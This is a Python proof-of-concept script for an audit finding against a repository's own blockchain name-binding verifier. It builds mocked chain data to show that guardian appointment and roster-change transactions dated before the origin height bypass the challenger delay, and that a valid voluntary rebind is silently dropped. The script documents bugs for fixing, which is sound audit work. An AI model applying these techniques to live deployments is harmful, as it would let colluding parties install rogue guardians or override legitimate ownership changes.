#!/usr/bin/env python3
"""PoC for H-S3-09 (Class I — HIGH):
Premature Revision-1 `0x0d -> 0x0e` & `0x0f` (`h < h_origin`) Bypassing Post-Origin
Challenger Delay & `valid_from_height`, AND Pre-`h_bind` `capacity/1` + Handover
Silently Dropping Valid Post-Emancipation `0x13` Voluntary Rebinds!

Proves BOTH exploits LIVE against unmodified tools/seallink_verifier.py (strict Draft 2020-12 ON):
  1. Part A1 (Pre-Origin Revision-1 0x0d -> 0x0e):
     - Origin anchors at h_origin = 748500 with valid_from_height = 748500 and
       initial_guardian_commitment committing to HONEST guardian G_honest.
     - Colluding disposer+arbiter+issuer spend initial vacant_utxo at h_app = 748300 (< h_origin!)
       via 0x0d appointing arbitrary G_evil (bypassing C_honest!), and activate G_evil via 0x0e
       at h_act = 748444 (< h_origin!) — BEFORE origin/1 even exists on chain!
     - Tier1Verifier (trace_slot L8544-8826) NEVER checks h_stx >= h_origin -> ADMITS G_evil
       as IMMEDIATELY ACTIVE at h_origin = 748500 with ZERO post-origin challenger delay!
  2. Part A2 (Pre-Origin 0x0f Roster Replacement):
     - 0x0f roster change confirms at h_rtx = 748300 (< h_origin = 748500!) with
       effective_delay_blocks = 144.
     - Tier1Verifier (L8967, L9052: `roster_eff_h = max(h_origin, h_rtx + 144) = 748500`)
       NEVER checks h_rtx >= h_origin -> Rev 2 takes effect IMMEDIATELY at h_origin = 748500!
  3. Part B (Pre-h_bind capacity/1 + Handover Drops Post-Emancipation 0x13):
     - Origin anchors at 748300, B_1 FIRSTUPDATE at 748400, capacity/1 confirms at h_cap = 748450
       (< h_bind = 748500!), cooperative handover completes at u_xfer = 748460, u_self = 748470
       (< h_bind = 748500!), and binding_seal confirms at h_bind = 748500.
     - Adult then executes a 100% VALID 0x13 voluntary rebind (B_1 -> B_2) at h_13 = 748600
       (> h_bind), maturing at 748744 and activating Step 3 at 748744!
     - Because the automaton starts at `cur_h = h_bind = 748500` (L7790) and `_add_cand(cap_confirmed_height)`
       (L7815) drops `748450 < 748500` AND `emanc_hs` (`748460, 748470 < 748500`), `is_autonomous`
       stays False throughout the ENTIRE automaton loop -> L7865 SILENTLY DROPS the valid 0x13 at 748600
       and post-loop L8376 returns B_1 instead of B_2!
     - Negative Control: Moving h_cap=748510, u_xfer=748520, u_self=748530 (> h_bind=748500)
       with identical 0x13 at 748600 cleanly promotes B_2!
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
from seallink_verifier import (
    ALL_OPTIONAL_MODULES,
    ChainView,
    Tier1Verifier,
    make_name_history,
    make_segwit_input,
)

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
SIG_HEX = "30440220" + ("11" * 32) + "0220" + ("22" * 32) + "01"


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-h-s3-09:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def _h32(label: str) -> str:
    return sl.sha256(f"poc-h-s3-09:{label}".encode()).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def _append_u(
    upds: list[dict[str, Any]],
    name: str,
    prev_pol: dict[str, Any],
    new_pol: dict[str, Any],
    new_spk_hex: str,
    h: int,
    btimes: dict[str, int],
    txid: str,
    *,
    val: dict[str, Any] | None = None,
    opreturn_hex: str | None = None,
) -> dict[str, Any]:
    val_b = b"{}" if not val else sl.jcs_encode(val)
    prev = upds[-1]
    u: dict[str, Any] = {
        "block_hash": _bh(h),
        "block_time": btimes[str(h)],
        "confirmed_height": h,
        "op": "NAME_UPDATE",
        "output_script_hex": sl.encode_name_output("NAME_UPDATE", bytes.fromhex(new_spk_hex), name=name.encode(), value=val_b).hex(),
        "owner_policy": new_pol,
        "prev_input": {"sighash_bytes": [0x01], "txid": prev["txid"], "vout": prev["vout"], "witness_policy": prev_pol},
        "txid": txid,
        "vout": 0,
    }
    if opreturn_hex is not None:
        u["opreturn_hex"] = opreturn_hex
    upds.append(u)
    return u


def _make_chain_skeleton() -> tuple[dict[str, Any], dict[str, int], dict[str, Any], str]:
    tip_h = 750000
    now = 1770000000
    blks = {_bh(h): h for h in range(748000, tip_h + 1)}
    btimes = {str(h): now - (tip_h - h) * 600 for h in range(748000, tip_h + 1)}
    fund_k = _kp("funder")
    fund_txid = _h32("fund")
    ch = {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": _bh(tip_h)},
            "end": {"height": tip_h, "hash": _bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {},
        "txs": {
            fund_txid: {
                "block_hash": _bh(748000),
                "block_time": btimes["748000"],
                "confirmed_height": 748000,
                "outputs": {"0": {"script_pubkey_hex": fund_k["p2wpkh_spk"], "value_sat": 1_000_000}},
            }
        },
    }
    return ch, btimes, fund_k, fund_txid


def main() -> None:
    # =========================================================================
    # PART A1 & A2: Premature Revision-1 0x0d -> 0x0e AND 0x0f at h < h_origin!
    # =========================================================================
    ch_a, btimes, fund_k, fund_txid = _make_chain_skeleton()
    ki_o, ki_cred = _kp("iss-o"), _kp("iss-cred")
    kd, ka, kc, kw_o, k_bs, k_ss = _kp("disp"), _kp("arb"), _kp("chal"), _kp("ward"), _kp("bs"), _kp("ss")
    kg_honest, kg_evil_o, kg_evil_gr, kg_evil_s = _kp("gh"), _kp("ge-o"), _kp("ge-gr"), _kp("ge-s")

    def w_in(ptx: str = fund_txid, pv: int = 0, ki: dict[str, Any] = fund_k) -> dict[str, Any]:
        return make_segwit_input(ptx, pv, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"])

    def add_tx(c: dict[str, Any], txid: str, h: int, outputs: dict[str, Any], inputs: list[dict[str, Any]] | None = None, opret: str | None = None, version: int | None = None) -> None:
        outs = copy.deepcopy(outputs)
        if opret is not None and "0" not in outs:
            outs["0"] = {"script_pubkey_hex": opret, "value_sat": 0}
        tx: dict[str, Any] = {
            "block_hash": _bh(h),
            "block_time": btimes[str(h)],
            "confirmed_height": h,
            "inputs": inputs if inputs is not None else [w_in()],
            "outputs": outs,
        }
        if version is not None:
            tx["version"] = version
        c["txs"][txid] = tx

    def add_name(c: dict[str, Any], name: str, reg: dict[str, Any], pol: dict[str, Any], val: dict[str, Any], fh: int, uh: int) -> dict[str, Any]:
        rec = make_name_history(name, reg, pol, val, first_height=fh, update_height=uh, firstupdate_self_funded=True)
        for u in rec["updates"]:
            u["block_hash"] = _bh(u["confirmed_height"])
            u["block_time"] = btimes[str(u["confirmed_height"])]
        c["names"][name] = rec
        return rec

    iss_reg = {"txid": _h32("iss-fu"), "vout": 0}
    iss_pin = {"name": "id/reg", "registration": iss_reg, "valid_from_height": 748500}
    iss_role_pin = {"name": "id/reg", "owner_policy": ki_o["owner_pol"], "registration": iss_reg, "role_policy": {"m": 1, "pks": [ki_cred["xonly"]]}}
    add_name(ch_a, "id/reg", iss_reg, ki_o["owner_pol"], {"link": {"cred": ki_cred["xonly"]}}, 748000, 748050)

    ge_reg = {"txid": _h32("ge-fu"), "vout": 0}
    ge_pin = {"name": "id/gevil", "owner_policy": kg_evil_o["owner_pol"], "registration": ge_reg}
    add_name(ch_a, "id/gevil", ge_reg, kg_evil_o["owner_pol"], {"link": {"grant": kg_evil_gr["xonly"]}}, 748000, 748050)

    vac_pol = {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(kd["pk33"], ka["pk33"])}
    vac_spk_b, vac_ws = sl.compile_script_policy(vac_pol)
    assert vac_ws is not None
    vac_spk = vac_spk_b.hex()

    bseal_tx, sseal_tx, ros_tx, vac_tx, rseal_tx = _h32("bs-a"), _h32("ss-a"), _h32("ros-a"), _h32("vac-a"), _h32("rs-a")
    add_tx(ch_a, bseal_tx, 748200, {"0": {"script_pubkey_hex": k_bs["p2wpkh_spk"], "value_sat": 1000}})
    add_tx(ch_a, sseal_tx, 748200, {"0": {"script_pubkey_hex": k_ss["p2wpkh_spk"], "value_sat": 1000}})
    add_tx(ch_a, ros_tx, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})
    add_tx(ch_a, vac_tx, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})
    add_tx(ch_a, rseal_tx, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})

    gh_pin = {"name": "id/ghonest", "owner_policy": kg_honest["owner_pol"], "registration": {"txid": _h32("gh-fu"), "vout": 0}}
    q_one = {"den": 1, "min": 1, "num": 1}
    orig_p = {
        "binding_seal": {"script_policy": k_bs["owner_pol"], "txid": bseal_tx, "vout": 0},
        "claims": {"intended_name": "id/ward-a", "intended_owner_policy": kw_o["owner_pol"]},
        "genesis": GENESIS,
        "guardian_policy": {
            "appointment_delay_blocks": 144,
            "arbiter_pk": ka["pk33"],
            "challenger_pk": kc["pk33"],
            "disposer_pk": kd["pk33"],
            "quorums": {"contract_assent": q_one, "custody_change": q_one, "effect_grant": q_one, "routine_read": q_one},
            "revision": 1,
            "revision_size": 1,
            "roster_seal": {"script_policy": vac_pol, "txid": ros_tx, "vout": 0},
            "slots": [{"initial_guardian_commitment": sl.clause_commit(_h32("gsalt-h"), gh_pin), "slot": 1, "vacant_utxo": {"txid": vac_tx, "vout": 0}}],
        },
        "issuer": iss_role_pin,
        "name_recovery": {
            "arbiter_pk": ka["pk33"],
            "delay_blocks": 144,
            "disposer_pk": kd["pk33"],
            "mode": "dual_party_delayed",
            "recovery_seal": {"script_policy": vac_pol, "txid": rseal_tx, "vout": 0},
        },
        "network": "main",
        "origin_class": "agent",
        "request_sha256": _h32("req-a"),
        "status_seal": {"script_policy": k_ss["owner_pol"], "txid": sseal_tx, "vout": 0},
        "subject_initial_key": kw_o["xonly"],
        "type": "seallink-origin/1",
    }
    orig_env = sl.sign_envelope(orig_p, [ki_cred["sk"]])
    oid_a = sl.object_id(orig_p)
    orig_atx = _h32("orig-atx-a")
    # Origin anchored at h_origin = 748500 (matching valid_from_height = 748500!)
    add_tx(ch_a, orig_atx, 748500, {}, opret=sl.encode_opreturn(0x09, sl.content_addr(orig_env)).hex())
    wa_reg = {"txid": _h32("wa-fu"), "vout": 0}
    wa_bnd = {
        "binding_mode": "initial",
        "genesis": GENESIS,
        "name": "id/ward-a",
        "network": "main",
        "origin_id": oid_a,
        "owner_policy": kw_o["owner_pol"],
        "registration": wa_reg,
        "seq": 1,
        "type": "seallink-name-binding/1",
    }
    bind_a = _h32("bind-a")
    ch_a["txs"][bseal_tx]["outputs"]["0"]["spent_by_txid"] = bind_a
    add_tx(ch_a, bind_a, 748520, {}, inputs=[w_in(bseal_tx, 0, k_bs)], opret=sl.encode_opreturn(0x0c, sl.object_id(wa_bnd), reg_txid_hex=wa_reg["txid"], reg_vout=0).hex())
    add_name(ch_a, "id/ward-a", wa_reg, kw_o["owner_pol"], {"link": {"origin": oid_a}}, 748510, 748530)

    # Exploit A1: Spend initial vacant_utxo via 0x0d at h_app = 748300 (< h_origin=748500 AND < valid_from_height=748500!)
    # and activate G_evil via 0x0e at h_act = 748444 (< h_origin=748500!) — ZERO post-origin challenger delay!
    pend_pol = {"delay_blocks": 144, "keys": {"challenger": kc["pk33"], "disposer": kd["pk33"], "guardian": kg_evil_s["pk33"]}, "kind": "branch", "template": "guardian_slot_pending"}
    act_pol = {"keys": sl.canonical_branch_pair(kd["pk33"], kg_evil_s["pk33"]), "kind": "branch", "template": "either_of_2"}
    pend_spk_b, pend_ws = sl.compile_script_policy(pend_pol)
    act_spk_b, _ = sl.compile_script_policy(act_pol)
    assert pend_ws is not None
    ge_rec_p = {
        "activation_mode": "appointed",
        "active_policy": act_pol,
        "effective_delay_blocks": 144,
        "genesis": GENESIS,
        "guardian": ge_pin,
        "issuer": iss_role_pin,
        "network": "main",
        "origin_id": oid_a,
        "pending_policy": pend_pol,
        "pending_vout": 1,
        "prev_outpoint": {"txid": vac_tx, "vout": 0},
        "revision": 1,
        "slot": 1,
        "term": {"mode": "indefinite"},
        "type": "seallink-guardian/1",
    }
    ge_rec_env = sl.sign_envelope(ge_rec_p, [ki_cred["sk"]])
    ge_assent_p = {
        "expires_at": btimes["748300"] + 3600,
        "genesis": GENESIS,
        "issued_at": btimes["748300"] - 60,
        "network": "main",
        "nonce": _h32("ge-assent"),
        "party_id": "ge",
        "party_name": "id/gevil",
        "party_role": "guardian",
        "target_id": sl.object_id(ge_rec_p),
        "target_type": "seallink-guardian/1",
        "type": "seallink-assent/1",
    }
    ge_assent_env = sl.sign_envelope(ge_assent_p, [kg_evil_gr["sk"]])
    app_tx, act0e_tx = _h32("pre-0x0d"), _h32("pre-0x0e")
    ch_a["txs"][vac_tx]["outputs"]["0"]["spent_by_txid"] = app_tx
    add_tx(
        ch_a,
        app_tx,
        748300,  # 200 blocks BEFORE h_origin = 748500!
        {"1": {"script_pubkey_hex": pend_spk_b.hex(), "spent_by_txid": act0e_tx, "value_sat": 1000}},
        inputs=[{"prev_txid": vac_tx, "prev_vout": 0, "script_sig_hex": "", "witness": ["", SIG_HEX, SIG_HEX, vac_ws.hex()]}],
        opret=sl.encode_opreturn(0x0d, sl.content_addr(ge_rec_env)).hex(),
    )
    add_tx(
        ch_a,
        act0e_tx,
        748444,  # 56 blocks BEFORE h_origin = 748500!
        {
            "0": {"script_pubkey_hex": act_spk_b.hex(), "value_sat": 1000},
            "1": {"script_pubkey_hex": sl.encode_opreturn(0x0e, sl.object_id(ge_rec_p)).hex(), "value_sat": 0},
        },
        inputs=[{"prev_txid": app_tx, "prev_vout": 1, "script_sig_hex": "", "sequence": 144, "witness": [SIG_HEX, "", "", pend_ws.hex()]}],
        version=2,
    )
    ob_a = {
        "guardian_assents": [ge_assent_env],
        "guardian_records": [ge_rec_env],
        "name_binding": wa_bnd,
        "name_binding_txid": bind_a,
        "origin": orig_env,
        "origin_anchor_txid": orig_atx,
    }
    v_a = Tier1Verifier(
        trusted_origin_issuer_pins=[iss_pin],
        enabled_modules=ALL_OPTIONAL_MODULES,
        enforce_schemas=True,
        require_jsonschema=True,
    )
    # At exact h_bind = 748520 (only 20 blocks after h_origin, FAR < appointment_delay_blocks = 144!),
    # G_evil is ALREADY ACTIVE with ZERO post-origin challenger delay!
    st_a1, err_a1 = v_a.verify_origin_and_status(ob_a, ChainView(ch_a), at_height=748520)
    assert err_a1 is None and st_a1 is not None, (st_a1, err_a1)
    assert st_a1["slots"][1]["state"] == "active" and st_a1["slots"][1]["guardian_name"] == "id/gevil", st_a1["slots"]
    print("[EXPLOIT CONFIRMED — Part A1] Pre-origin 0x0d (748300) -> 0x0e (748444) before h_origin=748500 installs arbitrary id/gevil immediately active at h_bind=748520 (0-block post-origin challenger delay, bypassing initial_guardian_commitment & valid_from_height)!")

    # Exploit A2: Pre-origin 0x0f confirmed at 748300 (< h_origin=748500!) replaces guardian_policy IMMEDIATELY at h_origin=748500!
    ch_a2 = copy.deepcopy(ch_a)
    kd2, ka2, kc2 = _kp("disp2"), _kp("arb2"), _kp("chal2")
    vac2_pol = {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(kd2["pk33"], ka2["pk33"])}
    vac2_spk = sl.compile_script_policy(vac2_pol)[0].hex()
    ros2_p = {
        "arbiter_pk": ka2["pk33"],
        "challenger_pk": kc2["pk33"],
        "disposer_pk": kd2["pk33"],
        "effective_delay_blocks": 144,
        "genesis": GENESIS,
        "issuer": iss_role_pin,
        "network": "main",
        "next_roster_policy": vac2_pol,
        "next_roster_vout": 1,
        "origin_id": oid_a,
        "prev_revision": 1,
        "prev_roster_outpoint": {"txid": ros_tx, "vout": 0},
        "quorums": orig_p["guardian_policy"]["quorums"],
        "revision": 2,
        "revision_size": 1,
        "slots": [{"action": "new_vacant", "new_vacant_policy": vac2_pol, "new_vacant_vout": 2, "slot": 1}],
        "type": "seallink-guardian-roster/1",
    }
    ros2_env = sl.sign_envelope(ros2_p, [ki_cred["sk"]])
    ros2_tx = _h32("pre-0x0f")
    ch_a2["txs"][ros_tx]["outputs"]["0"]["spent_by_txid"] = ros2_tx
    add_tx(
        ch_a2,
        ros2_tx,
        748300,  # 200 blocks BEFORE h_origin = 748500!
        {"1": {"script_pubkey_hex": vac2_spk, "value_sat": 1000}, "2": {"script_pubkey_hex": vac2_spk, "value_sat": 1000}},
        inputs=[{"prev_txid": ros_tx, "prev_vout": 0, "script_sig_hex": "", "witness": ["", SIG_HEX, SIG_HEX, vac_ws.hex()]}],
        opret=sl.encode_opreturn(0x0f, sl.content_addr(ros2_env)).hex(),
    )
    ob_a2 = {**ob_a, "roster_records": [ros2_env]}
    st_a2, err_a2 = v_a.verify_origin_and_status(ob_a2, ChainView(ch_a2), at_height=748520)
    assert err_a2 is None and st_a2 is not None and st_a2["roster"]["revision"] == 2 and st_a2["roster"]["disposer_pk"] == kd2["pk33"], (st_a2, err_a2)
    print("[EXPLOIT CONFIRMED — Part A2] Pre-origin 0x0f (748300 < h_origin=748500) immediately replaces Rev 1 -> Rev 2 at h_bind=748520 with 0 post-origin notice delay!")

    # =========================================================================
    # PART B: Pre-h_bind capacity/1 + handover causes [h_bind, eval_h] loop to
    #         SILENTLY DROP valid post-emancipation 0x13 voluntary rebind!
    # =========================================================================
    def _run_part_b(*, h_cap: int, h_xfer: int, h_self: int) -> tuple[dict[str, Any] | None, str | None]:
        ch_b, btimes_b, fund_k_b, fund_txid_b = _make_chain_skeleton()
        kadult, kb2_b, k_ss2 = _kp("adult-b"), _kp("b2-b"), _kp("ss2-b")

        def w_in_b(ptx: str = fund_txid_b, pv: int = 0, ki: dict[str, Any] = fund_k_b) -> dict[str, Any]:
            return make_segwit_input(ptx, pv, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"])

        add_name(ch_b, "id/reg", iss_reg, ki_o["owner_pol"], {"link": {"cred": ki_cred["xonly"]}}, 748000, 748050)
        bs_b, ss_b, ros_b, vac_b, rs_b = _h32("bs-b"), _h32("ss-b"), _h32("ros-b"), _h32("vac-b"), _h32("rs-b")
        add_tx(ch_b, bs_b, 748200, {"0": {"script_pubkey_hex": k_bs["p2wpkh_spk"], "value_sat": 1000}})
        add_tx(ch_b, ss_b, 748200, {"0": {"script_pubkey_hex": k_ss["p2wpkh_spk"], "value_sat": 1000}})
        add_tx(ch_b, ros_b, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})
        add_tx(ch_b, vac_b, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})
        add_tx(ch_b, rs_b, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})
        orig_pb = copy.deepcopy(orig_p)
        orig_pb["binding_seal"]["txid"] = bs_b
        orig_pb["status_seal"]["txid"] = ss_b
        orig_pb["guardian_policy"]["roster_seal"]["txid"] = ros_b
        orig_pb["guardian_policy"]["slots"][0]["vacant_utxo"]["txid"] = vac_b
        orig_pb["name_recovery"]["recovery_seal"]["txid"] = rs_b
        orig_pb["claims"]["intended_name"] = "id/ward-b"
        orig_eb = sl.sign_envelope(orig_pb, [ki_cred["sk"]])
        oid_b = sl.object_id(orig_pb)
        atx_b = _h32("atx-b")
        add_tx(ch_b, atx_b, 748300, {}, opret=sl.encode_opreturn(0x09, sl.content_addr(orig_eb)).hex())

        wb_reg = {"txid": _h32("wb-fu"), "vout": 0}
        wb_bnd = {
            "binding_mode": "initial",
            "genesis": GENESIS,
            "name": "id/ward-b",
            "network": "main",
            "origin_id": oid_b,
            "owner_policy": kw_o["owner_pol"],
            "registration": wb_reg,
            "seq": 1,
            "type": "seallink-name-binding/1",
        }
        bind_b = _h32("bind-b")
        ch_b["txs"][bs_b]["outputs"]["0"]["spent_by_txid"] = bind_b
        add_tx(ch_b, bind_b, 748500, {}, inputs=[w_in_b(bs_b, 0, k_bs)], opret=sl.encode_opreturn(0x0c, sl.object_id(wb_bnd), reg_txid_hex=wb_reg["txid"], reg_vout=0).hex())

        # capacity/1 confirmed at h_cap (either < h_bind=748500 or > h_bind=748500)
        cap_p = {
            "basis_sha256": _h32(f"cap-basis-{h_cap}"),
            "genesis": GENESIS,
            "issued_at": btimes_b[str(h_cap)] - 60,
            "issuer": iss_role_pin,
            "network": "main",
            "next_status_policy": k_ss2["owner_pol"],
            "next_status_vout": 1,
            "origin_id": oid_b,
            "status_prev_outpoint": {"txid": ss_b, "vout": 0},
            "subject_new_owner_policy": kadult["owner_pol"],
            "type": "seallink-capacity/1",
        }
        cap_env = sl.sign_envelope(cap_p, [ki_cred["sk"]])
        cap_tx = _h32(f"cap-{h_cap}")
        ch_b["txs"][ss_b]["outputs"]["0"]["spent_by_txid"] = cap_tx
        add_tx(
            ch_b,
            cap_tx,
            h_cap,
            {"1": {"script_pubkey_hex": k_ss2["p2wpkh_spk"], "value_sat": 1000}},
            inputs=[w_in_b(ss_b, 0, k_ss)],
            opret=sl.encode_opreturn(0x09, sl.content_addr(cap_env)).hex(),
        )

        # B_1: FIRSTUPDATE at 748400 -> handover transfer to kadult at h_xfer -> self-update at h_self -> 0x13 at 748600!
        wb_rec = make_name_history("id/ward-b", wb_reg, kw_o["owner_pol"], {"link": {"origin": oid_b}}, first_height=748400, first_only=True, firstupdate_self_funded=True)
        wb_rec["updates"][0]["block_hash"] = _bh(748400)
        wb_rec["updates"][0]["block_time"] = btimes_b["748400"]
        ch_b["names"]["id/ward-b"] = wb_rec
        _append_u(wb_rec["updates"], "id/ward-b", kw_o["owner_pol"], kadult["owner_pol"], kadult["p2wpkh_spk"], h_xfer, btimes_b, _h32(f"xfer-{h_xfer}"))
        _append_u(wb_rec["updates"], "id/ward-b", kadult["owner_pol"], kadult["owner_pol"], kadult["p2wpkh_spk"], h_self, btimes_b, _h32(f"self-{h_self}"), val={"link": {"origin": oid_b}})

        # Valid 0x13 (B_1 -> B_2) at h_13 = 748600 (> h_bind = 748500!), maturing at 748744
        b2_reg_b = {"txid": _h32("b2b-fu"), "vout": 0}
        off_b = _h32("b2b-off")
        b2_rec_b = add_name(ch_b, "id/b2-b", b2_reg_b, kb2_b["owner_pol"], {}, 748540, 748550)
        _append_u(b2_rec_b["updates"], "id/b2-b", kb2_b["owner_pol"], kb2_b["owner_pol"], kb2_b["p2wpkh_spk"], 748560, btimes_b, off_b)
        add_tx(ch_b, off_b, 748560, {"1": {"script_pubkey_hex": kb2_b["p2wpkh_spk"], "value_sat": 1000}}, inputs=[w_in_b(b2_rec_b["updates"][1]["txid"], 0, kb2_b)], version=0x7100)
        _append_u(b2_rec_b["updates"], "id/b2-b", kb2_b["owner_pol"], kb2_b["owner_pol"], kb2_b["p2wpkh_spk"], 748744, btimes_b, _h32("b2b-s3"), val={"link": {"origin": oid_b}})

        b2_vol_b = {
            "binding_mode": "voluntary",
            "consent_outpoint": {"txid": off_b, "vout": 1},
            "delay_blocks": 144,
            "genesis": GENESIS,
            "name": "id/b2-b",
            "network": "main",
            "origin_id": oid_b,
            "owner_policy": kb2_b["owner_pol"],
            "registration": b2_reg_b,
            "seq": 2,
            "supersedes_binding_id": sl.object_id(wb_bnd),
            "type": "seallink-name-binding/1",
        }
        tx13_b = _h32(f"tx13-b-{h_cap}")
        f13_b = sl.encode_opreturn(0x13, sl.object_id(b2_vol_b), b2_reg_txid_hex=b2_reg_b["txid"], b2_reg_vout=0, delay_blocks=144).hex()
        prev_wb_tx = wb_rec["updates"][-1]["txid"]
        _append_u(wb_rec["updates"], "id/ward-b", kadult["owner_pol"], kadult["owner_pol"], kadult["p2wpkh_spk"], 748600, btimes_b, tx13_b, opreturn_hex=f13_b)
        add_tx(ch_b, tx13_b, 748600, {}, inputs=[w_in_b(prev_wb_tx, 0, kadult), w_in_b(off_b, 1, kb2_b)], opret=f13_b, version=0x7100)

        ob_b = {
            "capacity_record": cap_env,
            "name_binding": wb_bnd,
            "name_binding_txid": bind_b,
            "origin": orig_eb,
            "origin_anchor_txid": atx_b,
            "voluntary_rebind_bindings": [b2_vol_b],
        }
        v_b = Tier1Verifier(
            trusted_origin_issuer_pins=[{"name": "id/reg", "registration": iss_reg}],
            enabled_modules=ALL_OPTIONAL_MODULES,
            enforce_schemas=True,
            require_jsonschema=True,
        )
        return v_b.verify_origin_and_status(ob_b, ChainView(ch_b))

    # Negative Control Part B: h_cap=748510 > h_bind=748500 -> automaton transitions to autonomous -> 0x13 PROMOTES id/b2-b!
    st_b_ok, err_b_ok = _run_part_b(h_cap=748510, h_xfer=748520, h_self=748530)
    assert err_b_ok is None and st_b_ok is not None and st_b_ok["capacity"] == "autonomous" and st_b_ok["binding"]["name"] == "id/b2-b", (st_b_ok, err_b_ok)
    print("[PASS] Negative control Part B: h_cap=748510 > h_bind=748500 -> valid 0x13 at 748600 PROMOTES id/b2-b")

    # Exploit Part B: h_cap=748450 < h_bind=748500, u_xfer=748460, u_self=748470 (< h_bind=748500!) ->
    # [h_bind, eval_h] loop drops cap_confirmed_height & emanc_hs -> SILENTLY IGNORES valid 0x13 at 748600, leaving id/ward-b active!
    st_b_bug, err_b_bug = _run_part_b(h_cap=748450, h_xfer=748460, h_self=748470)
    assert err_b_bug is None and st_b_bug is not None and st_b_bug["capacity"] == "autonomous", (st_b_bug, err_b_bug)
    assert st_b_bug["binding"]["name"] == "id/ward-b" and st_b_bug["voluntary_rebind_events"] == [], st_b_bug
    print("[EXPLOIT CONFIRMED — Part B] Pre-h_bind capacity/1 (748450 < h_bind=748500) + handover (748460/748470) is skipped by cur_h=h_bind automaton loop -> valid post-emancipation 0x13 at 748600 SILENTLY DROPPED (returns id/ward-b instead of id/b2-b)!")
    print("ALL H-S3-09 ASSERTIONS PASSED (Class I — HIGH).")


if __name__ == "__main__":
    main()
